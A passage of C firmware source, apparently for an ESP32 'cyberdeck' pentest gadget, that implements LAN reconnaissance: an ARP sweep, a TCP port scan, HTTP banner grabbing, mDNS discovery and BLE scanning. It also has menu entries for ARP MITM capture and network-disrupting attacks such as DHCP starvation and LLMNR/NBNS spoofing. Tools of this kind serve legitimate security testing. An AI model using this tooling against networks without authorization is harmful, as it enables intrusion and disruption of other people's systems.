  size_t len = fim ? (size_t)(fim - ini + 1) : reconSalvarLen - reconSalvarOff;
  const char *e = penIniciaSessao();
  if (!e) {
    if (!usbPrepara()) e = "preparo";
    else if (!usbGarantePasta("/cyberdeck/recon")) e = "pasta";
    else if (!usbAnexa("/cyberdeck/recon/scan.jsonl", ini, len)) e = "escrita";
  }
  e = penTerminaSessao(e);
  if (e) {
    eventoLog("Recon: resultado nao salvo (%s)", e); reconSemPendrive = true;
    reconSalvarPend = false; reconSalvarOff = reconSalvarLen;
    if (reconFase == RECON_PARADO && !fluxoAlvosRede(atual) && reconD) reconLiberaDados();
    if (atual == REDE_RECON) redesenha(TUDO);
    return;
  }
  reconSalvarOff += len; reconSalvarProx = millis() + 30;   // uma linha por vez, sem travar o loop
}
static void reconAvancaPorta() {
  reconFechaSocket();
  if (reconPortaIdx + 1 < recon::PORTA_N) { reconPortaIdx++; return; }
  reconPortaIdx = 0; reconHostIdx++;
}
static void reconPortaAbriu(const ReconHost &h, uint16_t p, int s) {
  portENTER_CRITICAL(&reconMux);
  if (reconD && reconHostIdx < reconN) reconD->hosts[reconHostIdx].portas |= (1u << reconPortaIdx);
  portEXIT_CRITICAL(&reconMux);
  if (recon::portaHttp(p)) {
    char host[20]; snprintf(host, sizeof host, "%u.%u.%u.%u", h.ip[0], h.ip[1], h.ip[2], h.ip[3]);
    size_t rn = recon::sondaHttp(reconHttpReq, sizeof reconHttpReq, host);
    if (rn) {
      send(s, reconHttpReq, rn, 0);
      reconHttpRespLen = 0; reconSock = s; reconSockEstado = 2; reconSockPrazo = millis() + 700;
      return;
    }
  }
  close(s); reconSock = -1; reconSockEstado = 0; reconAvancaPorta();
}
static void reconIniciaConexao(const ReconHost &h, uint16_t p) {
  reconFechaSocket();
  int s = socket(AF_INET, SOCK_STREAM, 0);
  if (s < 0) { reconAvancaPorta(); return; }
  int fl = fcntl(s, F_GETFL, 0); fcntl(s, F_SETFL, fl | O_NONBLOCK);
  struct sockaddr_in a = {};
  a.sin_family = AF_INET; a.sin_port = htons(p); memcpy(&a.sin_addr.s_addr, h.ip, 4);
  int r = connect(s, (struct sockaddr *)&a, sizeof a);
  if (r == 0) { reconPortaAbriu(h, p, s); return; }
  if (errno == EINPROGRESS) { reconSock = s; reconSockEstado = 1; reconSockPrazo = millis() + 120; return; }
  close(s); reconAvancaPorta();
}
static const char *RECON_MDNS_SERV[] = {"_http._tcp.local", "_https._tcp.local", "_ssh._tcp.local",
  "_smb._tcp.local", "_printer._tcp.local", "_workstation._tcp.local", "_ftp._tcp.local", "_telnet._tcp.local"};
static const uint8_t RECON_MDNS_N = 8;
static void reconIniciaMdns() {
  reconFechaSocket();
  reconUdp = socket(AF_INET, SOCK_DGRAM, 0);
  if (reconUdp >= 0) {
    struct sockaddr_in b = {}; b.sin_family = AF_INET;
    if (bind(reconUdp, (struct sockaddr *)&b, sizeof b) != 0) { close(reconUdp); reconUdp = -1; }
    else { int fl = fcntl(reconUdp, F_GETFL, 0); fcntl(reconUdp, F_SETFL, fl | O_NONBLOCK); }
  }
  reconQueryIdx = 0; reconQueryProx = millis(); reconMdnsFim = millis() + 1500;
  reconFase = RECON_MDNS;
}
static void reconEncerra(bool concluido) {
  if (!reconRodando()) return;
  reconFechaSocket(); reconFechaUdp(); reconDesregistraRx();
  if (concluido) { reconFase = RECON_FIM; eventoLog("Recon: concluido, %u hosts, %u mDNS", (unsigned)reconN, (unsigned)reconMdnsN); }
  else { reconFase = RECON_PARADO; eventoLog("Recon: parado (%u hosts)", (unsigned)reconN); }
  reconFlush();
}
static void paraRecon(bool preservar) {
  if (reconRodando()) reconEncerra(false);
  else if (reconFase == RECON_FIM && !preservar) reconFase = RECON_PARADO;
  if (!preservar && reconFase == RECON_PARADO && !reconSalvarPend && reconD) reconLiberaDados();
}
static bool iniciaRecon() {
  if (reconRodando()) return true;
  reconErro = nullptr; reconSemPendrive = false;
  if (reconSalvarPend) { eventoLog("Recon: aguarde salvar"); return false; }
  if (!wifiConectado()) { reconErro = redetexto::I[redetexto::I_SEM_WIFI]; eventoLog("Recon: conecte ao Wi-Fi primeiro"); return false; }
  if (mitmEstado != MITM_PARADO) paraMitm();
  if (mitmEstado == MITM_RESTAURANDO) { reconErro = redetexto::I[redetexto::I_RESTAURANDO]; return false; }
  redeserv::descarta(); redehttp::descarta(); redemon::descarta();
  if (!reconD) reconD = (ReconDados *)ps_malloc(sizeof(ReconDados));
  if (!reconD) { reconErro = redetexto::I[redetexto::I_FALHA_BUSCA]; eventoLog("Recon: sem PSRAM"); return false; }
  memset(reconD, 0, sizeof(ReconDados));
  reconN = reconMdnsN = 0; reconSalvarPend = false; reconSalvarOff = reconSalvarLen = 0;
  IPAddress a = WiFi.localIP(), m = WiFi.subnetMask();
  for (uint8_t i = 0; i < 4; i++) { reconLocal[i] = a[i]; reconMask[i] = m[i]; }
  if (esp_wifi_get_mac(WIFI_IF_STA, reconMac) != ESP_OK) {
    reconErro = redetexto::I[redetexto::I_FALHA_BUSCA]; eventoLog("Recon: falha ao ler MAC"); paraRecon(); return false;
  }
  reconNetif = esp_netif_get_handle_from_ifkey("WIFI_STA_DEF");
  if (!reconNetif) {
    reconErro = redetexto::I[redetexto::I_FALHA_BUSCA]; eventoLog("Recon: sem netif STA"); paraRecon(); return false;
  }
  if (esp_wifi_internal_reg_rxcb(WIFI_IF_STA, reconRx) != ESP_OK) {
    reconNetif = nullptr; reconErro = redetexto::I[redetexto::I_FALHA_BUSCA]; eventoLog("Recon: falha rx"); paraRecon(); return false;
  }
  uint32_t hosts = 0; uint8_t tmp[4];
  while (hosts < 254 && recon::ipPorIndice(reconLocal, reconMask, hosts + 1, tmp)) hosts++;
  reconTotal = (uint16_t)hosts; reconIdx = 0; reconEspera = 0;
  if (!reconTotal) {
    reconDesregistraRx(); reconErro = redetexto::I[redetexto::I_FALHA_BUSCA]; eventoLog("Recon: subrede sem hosts"); paraRecon(); return false;
  }
  reconFechaSocket(); reconFechaUdp();
  reconFase = RECON_ARP; reconInicio = millis(); reconProx = millis();
  eventoLog("Recon: iniciado em %u.%u.%u.%u (%u hosts)", reconLocal[0], reconLocal[1], reconLocal[2], reconLocal[3], (unsigned)reconTotal);
  return true;
}
static void cuidaReconAuto() {
  if ((atual != REDE_LEITURA && atual != REDE_ATAQUES) || !wifiConectado() || reconRodando() || reconSalvarPend || mitmEstado != MITM_PARADO) return;
  const char *ip = wifiIpAtual(); if (!ip[0] || !strcmp(reconAutoIp, ip)) return;
  snprintf(reconAutoIp, sizeof reconAutoIp, "%s", ip);
  paraRecon();
  eventoLog("Recon: varredura automatica em %s", wifiSsidAtual());
  if (!iniciaRecon()) eventoLog("Recon: varredura automatica nao iniciada");
}
static void cuidaRecon() {
  if (reconRodando() && !wifiConectado()) { reconErro = redetexto::I[redetexto::I_WIFI_CAIU]; reconAutoIp[0] = 0; reconEncerra(false); }
  if (reconRodando()) {
    uint32_t m = millis();
    if (reconFase == RECON_ARP) {
      if (reconIdx < reconTotal) {
        if ((int32_t)(m - reconProx) >= 0) {
          uint32_t i = ++reconIdx; uint8_t alvo[4];
          if (recon::ipPorIndice(reconLocal, reconMask, i, alvo) && memcmp(alvo, reconLocal, 4)) {
            static const uint8_t BC[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
            uint8_t f[42];
            if (remitm::montaArp(f, sizeof f, BC, reconMac, reconLocal, BC, alvo, true) == 42)
              esp_wifi_internal_tx(WIFI_IF_STA, f, 42);
          }
          reconProx = m + 3;
        }
      } else if (!reconEspera) reconEspera = m + 350;
      else if ((int32_t)(m - reconEspera) >= 0) {
        reconEspera = 0; reconFase = RECON_PORTA; reconHostIdx = 0; reconPortaIdx = 0; reconSockEstado = 0;
      }
    } else if (reconFase == RECON_PORTA) {
      if (reconSockEstado == 0) {
        ReconHost h;
        if (!reconCopiaHost(reconHostIdx, h)) reconIniciaMdns();
        else reconIniciaConexao(h, recon::porta(reconPortaIdx));
      } else if (reconSockEstado == 1) {
        fd_set wf; FD_ZERO(&wf); FD_SET(reconSock, &wf); struct timeval tv = {0, 0};
        int r = select(reconSock + 1, nullptr, &wf, nullptr, &tv);
        if (r > 0) {
          int err = 0; socklen_t el = sizeof err; getsockopt(reconSock, SOL_SOCKET, SO_ERROR, &err, &el);
          ReconHost h;
          if (reconCopiaHost(reconHostIdx, h)) {
            if (err == 0) { int s = reconSock; reconSock = -1; reconSockEstado = 0; reconPortaAbriu(h, recon::porta(reconPortaIdx), s); }
            else { reconFechaSocket(); reconAvancaPorta(); }
          } else { reconFechaSocket(); reconIniciaMdns(); }
        } else if ((int32_t)(m - reconSockPrazo) >= 0) { reconFechaSocket(); reconAvancaPorta(); }
      } else if (reconSockEstado == 2) {
        char buf[256];
        ssize_t r = recv(reconSock, buf, sizeof buf, 0); int erroRecv = errno;
        if (r > 0) {
          size_t cp = (size_t)min((int)r, (int)(sizeof reconHttpResp - 1 - reconHttpRespLen));
          if (cp) { memcpy(reconHttpResp + reconHttpRespLen, buf, cp); reconHttpRespLen += (uint16_t)cp; reconHttpResp[reconHttpRespLen] = 0; }
        }
        bool pronto = reconHttpRespLen >= sizeof reconHttpResp - 1 || (reconHttpRespLen && strstr(reconHttpResp, "</title>")) || (r == 0 && reconHttpRespLen);
        if (pronto || (r < 0 && !recon::erroRecvTemporario(erroRecv)) || (int32_t)(m - reconSockPrazo) >= 0) {
          if (reconHttpRespLen) {
            char srv[24], tit[44];
            recon::extraiBannerHttp(reconHttpResp, reconHttpRespLen, srv, sizeof srv, tit, sizeof tit);
            portENTER_CRITICAL(&reconMux);
            if (reconD && reconHostIdx < reconN) {
              snprintf(reconD->hosts[reconHostIdx].servidor, sizeof reconD->hosts[reconHostIdx].servidor, "%s", srv);
              snprintf(reconD->hosts[reconHostIdx].titulo, sizeof reconD->hosts[reconHostIdx].titulo, "%s", tit);
            }
            portEXIT_CRITICAL(&reconMux);
          }
          reconFechaSocket(); reconAvancaPorta();
        }
      }
    } else if (reconFase == RECON_MDNS) {
      if (reconUdp >= 0 && reconQueryIdx < RECON_MDNS_N && (int32_t)(m - reconQueryProx) >= 0) {
        uint8_t q[160];
        size_t qn = recon::consultaMdns(q, sizeof q, (uint16_t)(0x4344 + reconQueryIdx), RECON_MDNS_SERV[reconQueryIdx]);
        if (qn) {
          struct sockaddr_in dst = {}; dst.sin_family = AF_INET; dst.sin_port = htons(5353); dst.sin_addr.s_addr = htonl(0xE00000FB);
          sendto(reconUdp, q, qn, 0, (struct sockaddr *)&dst, sizeof dst);
        }
        reconQueryIdx++; reconQueryProx = m + 20;
      }
      for (int k = 0; k < 4 && reconUdp >= 0; k++) {
        uint8_t buf[512]; struct sockaddr_in de; socklen_t dl = sizeof de;
        ssize_t r = recvfrom(reconUdp, buf, sizeof buf, 0, (struct sockaddr *)&de, &dl);
        if (r <= 0) break;
        recon::MdnsInfo inf;
        if (recon::analisaMdns(buf, (size_t)r, inf) && (inf.nome[0] || inf.ip[0])) {
          char nome[72]; snprintf(nome, sizeof nome, "%s", inf.nome[0] ? inf.nome : inf.ip);
          bool dup = false;
          for (uint8_t i = 0; i < reconMdnsN; i++)
            if (!strcmp(reconD->mdns[i].nome, nome) && !strcmp(reconD->mdns[i].ip, inf.ip)) { dup = true; break; }
          if (!dup && reconMdnsN < RECON_MDNS_MAX) {
            snprintf(reconD->mdns[reconMdnsN].nome, sizeof reconD->mdns[reconMdnsN].nome, "%s", nome);
            snprintf(reconD->mdns[reconMdnsN].ip, sizeof reconD->mdns[reconMdnsN].ip, "%s", inf.ip);
            reconMdnsN++;
          }
        }
      }
      if ((int32_t)(m - reconMdnsFim) >= 0) reconEncerra(true);
    }
  }
  if ((atual == REDE_RECON || atual == REDE_LEITURA || atual == REDE_ATAQUES) && (reconRodando() || reconSalvarPend)) {
    uint32_t m = millis();
    if (!reconUltDesenho || m - reconUltDesenho >= 400) { reconUltDesenho = m; redesenha(CORPO); }
  }
}

#include "rede_servicos_tela.h"
#include "rede_http_tela.h"
#include "rede_monitor_tela.h"

static void desenhaRecon() {
  char t[144]; telaCabecalho(redetexto::T[redetexto::T_RECON], C_WIFI);
  if (reconErro) {
    telaErro(reconErro, wifiConectado() ? "tentar de novo" : "ver conexão", wifiConectado() ? B_RECON_INICIA : B_CONECTA);
    return;
  }
  if (!wifiConectado()) { telaErro(redetexto::I[redetexto::I_WIFI_CAIU], "ver conexão", B_CONECTA); return; }
  if (reconFase == RECON_PARADO && !reconN && !reconMdnsN) {
    blocoExplicacao(redetexto::I[redetexto::I_RECON], redetexto::I[redetexto::I_RECON_PRECISA]);
    centro(F_G, "pronto", 160, 92, OK);
    acao({8, 198, 304, 38}, "iniciar busca", B_RECON_INICIA, C_WIFI);
    return;
  }
  const char *estado = reconFase == RECON_ARP ? "buscando aparelhos" :
    reconFase == RECON_PORTA ? "testando portas e HTTP" : reconFase == RECON_MDNS ? "procurando mDNS" :
    reconSalvarPend ? "salvando no pendrive" : reconFase == RECON_FIM ? "concluído" : "parado";
  centro(F_G, estado, 160, 24, reconRodando() ? TEXTO : reconFase == RECON_FIM ? OK : MUDO);
  uint8_t n = 0; uint32_t abertas = 0;
  portENTER_CRITICAL(&reconMux);
  n = reconN;
  for (uint8_t i = 0; i < reconN; i++) {
    uint32_t mask = reconD ? reconD->hosts[i].portas : 0;
    for (uint8_t k = 0; k < recon::PORTA_N; k++) if (mask & (1u << k)) abertas++;
  }
  portEXIT_CRITICAL(&reconMux);
  if (reconFase == RECON_ARP) snprintf(t, sizeof t, "%u de %u endereços", (unsigned)reconIdx, (unsigned)reconTotal);
  else if (reconFase == RECON_PORTA && n) snprintf(t, sizeof t, "aparelho %u de %u", (unsigned)min((int)reconHostIdx + 1, (int)n), (unsigned)n);
  else snprintf(t, sizeof t, "%u aparelhos · %lu portas · %u mDNS", (unsigned)n, (unsigned long)abertas, (unsigned)reconMdnsN);
  if (reconSemPendrive) centro(F_P, redetexto::I[redetexto::I_SEM_PENDRIVE], 160, 44, OLHO);
  else centro(F_P, t, 160, 44, MUDO);
  int pag = max(1, ((int)n + RECON_POR_PAG - 1) / RECON_POR_PAG);
  if (pagina >= pag) pagina = 0;
  int y = 66;
  if (!n) centro(F_P, reconRodando() ? "aguardando respostas" : "nenhum aparelho encontrado", 160, 110, MUDO);
  for (int k = 0; k < RECON_POR_PAG; k++) {
    int idx = pagina * RECON_POR_PAG + k; if (idx >= n) break;
    ReconHost h; if (!reconCopiaHost((uint8_t)idx, h)) break;
    char ip[16], pts[64]; size_t pn = 0;
    snprintf(ip, sizeof ip, "%u.%u.%u.%u", h.ip[0], h.ip[1], h.ip[2], h.ip[3]);
    for (uint8_t j = 0; j < recon::PORTA_N; j++) if (h.portas & (1u << j)) {
      int w = snprintf(pts + pn, sizeof pts - pn, "%s%u", pn ? "," : "", recon::porta(j));
      if (w <= 0 || pn + (size_t)w >= sizeof pts) break;
      pn += (size_t)w;
    }
    if (!pn) snprintf(pts, sizeof pts, "sem portas abertas");
    if (h.servidor[0]) snprintf(t, sizeof t, "%s · %s", pts, h.servidor); else snprintf(t, sizeof t, "%s", pts);
    linhaAchado(y + k * 32, ip, t, nullptr, MUDO);
  }
  bool mais = pag > 1;
  acao({8, 198, mais ? 196 : 304, 38}, reconRodando() ? "parar" : (reconFase == RECON_FIM || reconN || reconMdnsN) ? "nova busca" : "iniciar busca",
       B_RECON_INICIA, reconRodando() ? OLHO : C_WIFI);
  if (mais) rodapePagina(pagina, pag, B_MAIS);
}

static void desenhaLeitura() {
  char t[96]; cabP("Leitura da rede");
  bool con = wifiConectado();
  bool queda = conQueda || (otawifi::modoEstacao && otawifi::estacaoQueda);
  if (con) {
    snprintf(t, sizeof t, "Wi-Fi: %s", wifiSsidAtual()); escreve(F_P, t, 12, 24, TEXTO, 190);
    snprintf(t, sizeof t, "IP %s", wifiIpAtual()); direita(F_P, t, 308, 24, MUDO);
    acao({8, 44, 304, 34}, "Reconhecimento (ARP/portas)", B_RECON_ABRE, C_WIFI);
    acao({8, 82, 304, 36}, "Interceptar tráfego (MITM)", B_MITM_ABRE, OLHO);
    acao({8, 124, 304, 36}, "Dados capturados", B_CAPTURAS_ABRE, C_WIFI);
    snprintf(t, sizeof t, "recon: %s", reconRodando() ? "ativo" : reconFase == RECON_FIM ? "concluído" : "parado");
    escreve(F_P, t, 12, 168, MUDO, 150);
    snprintf(t, sizeof t, "MITM: %s", mitmEstado == MITM_ATIVO ? "ativo" : mitmEstado == MITM_RESOLVENDO ? "resolvendo" : "parado");
    direita(F_P, t, 308, 168, MUDO);
  } else if (queda) {
    centro(F_G, "Wi-Fi caiu", 160, 54, OLHO);
    centro(F_P, "reconectando sozinho…", 160, 82, MUDO);
    acao({8, 150, 304, 40}, "Ver conexão", B_CONECTA, C_WIFI);
  } else {
    centro(F_P, "conecte a uma rede Wi-Fi para ler a rede", 160, 54, MUDO);
    acao({8, 90, 304, 42}, "Conectar a uma rede", B_CONECTA, C_WIFI);
    centro(F_P, "ARP, portas, HTTP, DNS e mDNS", 160, 150, APAGADO);
  }
}

static void desenhaAtaquesRede() {
  if (!wifiConectado()) {
    cabP("REDE / MITM");
    centro(F_G, "conecte-se a uma rede Wi-Fi", 160, 84, TEXTO);
    centro(F_P, redetexto::I[redetexto::I_SEM_WIFI_ACAO], 160, 108, MUDO);
    acao({8, 150, 304, 40}, "conectar a uma rede", B_CONECTA, C_WIFI);
    return;
  }
  static const ItemCat IT[] = {
    {"Reconhecimento", "ARP, portas, mDNS", nullptr, B_RECON_ABRE, 0, 0},
    {"Serviços", "SSDP/SNMP/MQTT", nullptr, B_SERVICOS_ABRE, 0, 0},
    {"Superfície HTTP", "métodos/caminhos", nullptr, B_HTTP_ABRE, 0, 0},
    {"MITM", "captura HTTP+DNS", nullptr, B_MITM_ABRE, 1, 2},
    {"Monitorar", "aparelhos novos", nullptr, B_MONITOR_ABRE, 0, 0},
    {"Disruptivos", "derruba a rede", nullptr, B_DISRUPT_ABRE, 1, 2},
    {"Dados", "ler o pendrive", "pen", B_CAPTURAS_ABRE, 0, 0},
    {"Eventos", "anel ao vivo", nullptr, B_EVENTOS, 0, 0},
  };
  desenhaGradeCat("REDE / MITM", IT, 8);
}

static void desenhaDisruptivos() {
  telaCabecalho(redetexto::T[redetexto::T_DISRUPTIVOS], OLHO);
  blocoExplicacao(redetexto::I[redetexto::I_DISRUPTIVOS], redetexto::I[redetexto::I_DISRUPTIVOS_RISCO]);
  textoQuebradoPalavras(F_P, "DHCP falso ou esgotado, respostas LLMNR/NBNS falsas e inundação ARP.", 12, 84, 296, 3, 15, TEXTO);
}

static void paraConexao() {
  paraRecon(); reconAutoIp[0] = 0;
  redeserv::alvoPronto = 0; redeserv::alvoPorta = 0;
  mitmAlvoTxt[0] = 0; mitmIpTxt[0] = 0;
  redeserv::descarta(); redehttp::descarta(); redemon::descarta();
  paraMitm();
  if (otawifi::modoEstacao || otawifi::iniciandoEstacao) otawifi::para();
  conQueda = false; conProx = 0; conRetry.ok();
  if (conEstado != CON_PARADO) {
    WiFi.disconnect(true); WiFi.mode(WIFI_OFF); conEstado = CON_PARADO; conIp[0] = 0; conErro = 0;
    eventoLog("wifi conectar: parado");
  }
}
static bool iniciaConexao() {
  conIp[0] = 0; conErro = 0; conQueda = false; conProx = 0; conRetry.ok();
  if (!conSsid[0]) { conEstado = CON_FALHOU; conErro = 1; return false; }
  if (conEstado == CON_CONECTANDO || conEstado == CON_OK) paraConexao();
  if (bleEstado == BLE_VARRANDO || bleEstado == BLE_INICIANDO) paraVarreduraBle();
  paraSpamBle();
  if (otawifi::ativo() || otawifi::modoEstacao) otawifi::para();
  if (!wifiPreparaRadio() || !wifimac::aplica(WIFI_IF_STA)) { conEstado = CON_FALHOU; conErro = 5; WiFi.mode(WIFI_OFF); return false; }
  WiFi.setAutoReconnect(false);
  WiFi.disconnect(); WiFi.setHostname("cyberdeck");
  WiFi.begin(conSsid, conSenha);
  conEstado = CON_CONECTANDO; conInicio = millis();
  eventoLog("wifi conectar: iniciando em \"%s\"", conSsid);
  return true;
}
static void cuidaConexao() {
  if (conEstado == CON_OK && conQueda) {
    uint32_t m = millis();
    if (WiFi.status() == WL_CONNECTED) {
      esp_wifi_set_ps(WIFI_PS_NONE); IPAddress ip = WiFi.localIP();
      snprintf(conIp, sizeof conIp, "%u.%u.%u.%u", (unsigned)ip[0], (unsigned)ip[1], (unsigned)ip[2], (unsigned)ip[3]);
      conQueda = false; conProx = 0; conRetry.ok();
      eventoLog("wifi conectar: reconectado ip=%s", conIp);
      if (atual == WIFI_CONECTA) redesenha(TUDO);
      else if (atual == INICIO) redesenha({0, 0, 144, 240});
      else if (fluxoAlvosRede(atual)) redesenha(CORPO);
      return;
    }
    if ((int32_t)(m - conProx) >= 0) {
      WiFi.disconnect(false);
      if (conSsid[0]) WiFi.begin(conSsid, conSenha);
      uint32_t espera = conRetry.falha(); conProx = m + espera;
      eventoLog("wifi conectar: nova tentativa em %lu ms", (unsigned long)espera);
    }
    return;
  }
  if (conEstado == CON_OK && WiFi.status() != WL_CONNECTED) {
    conQueda = true; conProx = millis() + conRetry.falha(); conIp[0] = 0;
    eventoLog("wifi conectar: conexao caiu, reconectando");
    if (atual == WIFI_CONECTA) redesenha(TUDO);
    else if (atual == INICIO) redesenha({0, 0, 144, 240});
    else if (fluxoAlvosRede(atual)) redesenha(CORPO);
    else if (atual == REDE_MITM || atual == REDE_MITM_ATIVO || atual == REDE_RECON || atual == REDE_ATAQUES) redesenha(CORPO);
    return;
  }
  if (conEstado != CON_CONECTANDO) return;
  uint32_t m = millis(); int st = WiFi.status();
  if (st == WL_CONNECTED) {
    IPAddress ip = WiFi.localIP();
    snprintf(conIp, sizeof conIp, "%u.%u.%u.%u", (unsigned)ip[0], (unsigned)ip[1], (unsigned)ip[2], (unsigned)ip[3]);
    conEstado = CON_OK; conProx = 0; conRetry.ok();
    int conhecida = credIndice(conSsid);
    if (conSenha[0] && (conhecida < 0 || strcmp(credRing[conhecida].senha, conSenha))) guardaCredencial(conSsid, "", conSenha, "manual", FONTE_MANUAL);
    eventoLog("wifi conectar: conectado ip=%s rssi=%d", conIp, (int)WiFi.RSSI());
    if (atual == WIFI_CONECTA) redesenha(TUDO); else if (atual == INICIO) redesenha({0, 0, 144, 240});
    return;
  }
  if (conProx) {
    if ((int32_t)(m - conProx) < 0) return;
    conProx = 0; WiFi.disconnect(false); WiFi.begin(conSsid, conSenha); conInicio = m;
    eventoLog("wifi conectar: tentativa %u", conRetry.falhas);
    return;
  }
  if (st == WL_CONNECT_FAILED || st == WL_NO_SSID_AVAIL || st == WL_CONNECTION_LOST || wifiretry::tempoInicial(m, conInicio)) {
    conErro = st == WL_NO_SSID_AVAIL ? 2 : st == WL_CONNECT_FAILED ? 3 : 4;
    if (wifiretry::permiteTentativa(conRetry.falhas)) {
      uint32_t espera = conRetry.falha(); conProx = m + espera;
      eventoLog("wifi conectar: status=%d; nova tentativa em %lu ms", st, (unsigned long)espera);
    } else {
      conProx = m + conRetry.falha();
      eventoLog("wifi conectar: ainda indisponivel; novas tentativas (status=%d)", st);
    }
  }
}

// ---------- Bluetooth LE: scan estendido do NimBLE (ble_gap_ext_disc) chamado direto.
// O controlador entrega os anuncios por BLE_GAP_EVENT_EXT_DISC.
static void anotaPacoteBle(uint8_t tipoAddr, const uint8_t *addr, int8_t sinal, bool conectavel, bool rsp, const uint8_t *data, uint8_t len) {
  char nomeCurto[32] = {}, nomeLongo[32] = {}, nome[32] = {};
  uint16_t fab = 0; bool temLongo = false;
  uint8_t i = 0;
  while (i < len) {                                    // varre as AD structures: [tam][tipo][dados]
    uint8_t l = data[i]; if (l == 0 || i + l >= len) break;
    uint8_t t = data[i + 1]; const uint8_t *v = data + i + 2; uint8_t vl = l - 1;
    if (t == 0x09 && vl) {                             // nome completo (tem prioridade)
      uint8_t k = min(vl, (uint8_t)(sizeof nomeLongo - 1));
      memcpy(nomeLongo, v, k); nomeLongo[k] = 0; temLongo = true;
    } else if (t == 0x08 && vl && !nomeCurto[0]) {     // nome curto (scan response costuma trazer)
      uint8_t k = min(vl, (uint8_t)(sizeof nomeCurto - 1));
      memcpy(nomeCurto, v, k); nomeCurto[k] = 0;
    }
    if (t == 0xFF && vl >= 2) fab = v[0] | v[1] << 8;  // company id
    i += l + 1;
  }
  const char *fonteNome = temLongo ? nomeLongo : nomeCurto;
  if (fonteNome[0]) {                                  // limpa controles e espacos nas pontas
    size_t n = 0; for (const uint8_t *q = (const uint8_t *)fonteNome; *q; q++) {
      if (*q >= 0x20 && *q != 0x7F) nome[n++] = (char)*q; else if (n && nome[n - 1] != ' ') nome[n++] = ' ';
    }
    while (n && nome[n - 1] == ' ') n--;
    nome[n] = 0;
  }
  bleCbN++; if (nome[0]) bleCbNome++;
  if (bleDbg) Serial.printf("cb %02X:%02X:%02X:%02X:%02X:%02X t%u %ddB pl%u %s%c %s\n",
    addr[5], addr[4], addr[3], addr[2], addr[1], addr[0], tipoAddr, sinal, len,
    conectavel ? "C" : "-", rsp ? '+' : '-', nome[0] ? nome : "-");
  portENTER_CRITICAL(&bleMux);
  int j = -1;
  for (uint8_t k = 0; k < bleQtd; k++) if (!memcmp(bleDisp[k].mac, addr, 6)) { j = k; break; }
  bool existente = j >= 0;
  if (j < 0 && bleQtd < BLE_MAX_DISP) {
    if (sinal >= -90) j = bleQtd++;                    // ignora sinal muito fraco (ruido de longe)
  }
  if (j < 0 && sinal >= -90) {                         // cheio: entra so se for mais forte que o mais fraco
    int fraco = 0; for (uint8_t k = 1; k < bleQtd; k++) if (bleDisp[k].sinal < bleDisp[fraco].sinal) fraco = k;
    if (sinal > bleDisp[fraco].sinal) j = fraco;
  }
  if (j >= 0) {
    DispBle &b = bleDisp[j];
    if (!existente) { memset(&b, 0, sizeof b); b.sinal = -128; }
    memcpy(b.mac, addr, 6); b.tipo = tipoAddr;
    if (sinal != -128 && (b.sinal == -128 || sinal > b.sinal)) b.sinal = sinal;
    if (!rsp) b.conectavel = conectavel;               // response nao muda a flag de conectavel
    if (fab) b.fabricante = fab;
    if (nome[0] && (!b.nome[0] || temLongo || !b.nomeLongo)) {   // nome longo substitui curto; curto nao apaga longo
      memcpy(b.nome, nome, sizeof b.nome); b.nome[sizeof b.nome - 1] = 0; b.nomeLongo = temLongo;
    }
  }
  portEXIT_CRITICAL(&bleMux);
}
static int eventoBleGap(struct ble_gap_event *ev, void *) {   // roda na tarefa do NimBLE: so anota
  if ((ev->type == BLE_GAP_EVENT_DISC || ev->type == BLE_GAP_EVENT_EXT_DISC) && bleEstado != BLE_VARRANDO) return 0;
  switch (ev->type) {
    case BLE_GAP_EVENT_DISC: {
      const struct ble_gap_disc_desc &d = ev->disc;
      bool rsp = d.event_type == BLE_HCI_ADV_RPT_EVTYPE_SCAN_RSP;
      bool con = d.event_type == BLE_HCI_ADV_RPT_EVTYPE_ADV_IND || d.event_type == BLE_HCI_ADV_RPT_EVTYPE_DIR_IND;
      anotaPacoteBle(d.addr.type, d.addr.val, d.rssi, con, rsp, d.data, d.length_data);
      break;
    }
    case BLE_GAP_EVENT_EXT_DISC: {                    // controlador novo entrega tudo por aqui
      const struct ble_gap_ext_disc_desc &d = ev->ext_disc;
      bool rsp = (d.props & BLE_HCI_ADV_SCAN_RSP_MASK) != 0 ||
                 ((d.props & BLE_HCI_ADV_LEGACY_MASK) && d.legacy_event_type == BLE_HCI_ADV_RPT_EVTYPE_SCAN_RSP);
      anotaPacoteBle(d.addr.type, d.addr.val, d.rssi, (d.props & BLE_HCI_ADV_CONN_MASK) != 0, rsp, d.data, d.length_data);
      break;
    }
    case BLE_GAP_EVENT_DISC_COMPLETE: bleFim = true; break;
  }
  return 0;
}
static void finalizaBle() {                             // ordena por sinal
  portENTER_CRITICAL(&bleMux);
  for (uint8_t i = 1; i < bleQtd; i++) { DispBle t = bleDisp[i]; int8_t j = i - 1;
    while (j >= 0 && bleDisp[j].sinal < t.sinal) { bleDisp[j + 1] = bleDisp[j]; j--; } bleDisp[j + 1] = t; }
  portEXIT_CRITICAL(&bleMux);
}
static void paraVarreduraBle() {
  if (bleEstado == BLE_VARRANDO) ble_gap_disc_cancel();
  bleEstado = BLE_PARADO; bleFim = false;
  finalizaBle();
}
static void reiniciaBle() { if (bleEstado == BLE_VARRANDO) paraVarreduraBle(); bleEstado = BLE_INICIANDO; }
static bool garanteBle() {
  if (blePronto) return true;
  BTStatus r = BLE.begin("CyberDeck"); blePronto = static_cast<bool>(r);
  if (!blePronto) { bleEstado = BLE_FALHOU; eventoLog("ble begin falhou (%s)", r.toString()); }
  return blePronto;
}
static void iniciaVarreduraBle() {
  if (!garanteBle()) return;
  if (apLigado) paraAp();                              // mesma antena 2,4 GHz: BLE nao divide com o AP
  portENTER_CRITICAL(&bleMux); bleQtd = 0; portEXIT_CRITICAL(&bleMux);
  bleCbN = bleCbNome = 0; bleFim = false;
  struct ble_gap_ext_disc_params p = {};
  p.itvl = blescan::unidades625us(bleIntMs);
  p.window = blescan::unidades625us(min(bleJanMs, bleIntMs));
  p.passive = bleAtivo ? 0 : 1;
  bleEstado = BLE_VARRANDO; bleInicio = millis();
  int rc = ble_gap_ext_disc(BLE.getOwnAddressType(), blescan::duracao10ms(bleDuracao), 0, 0, 0, 0, &p, nullptr, eventoBleGap, nullptr);
  if (rc != 0) { bleEstado = BLE_FALHOU; eventoLog("ble scan falhou rc=%d", rc); }
}
static void cuidaBle() {
  if (bleEstado == BLE_INICIANDO) { iniciaVarreduraBle(); if (atual == BT_SCAN) redesenha(TUDO); return; }
  if (bleEstado != BLE_VARRANDO) return;
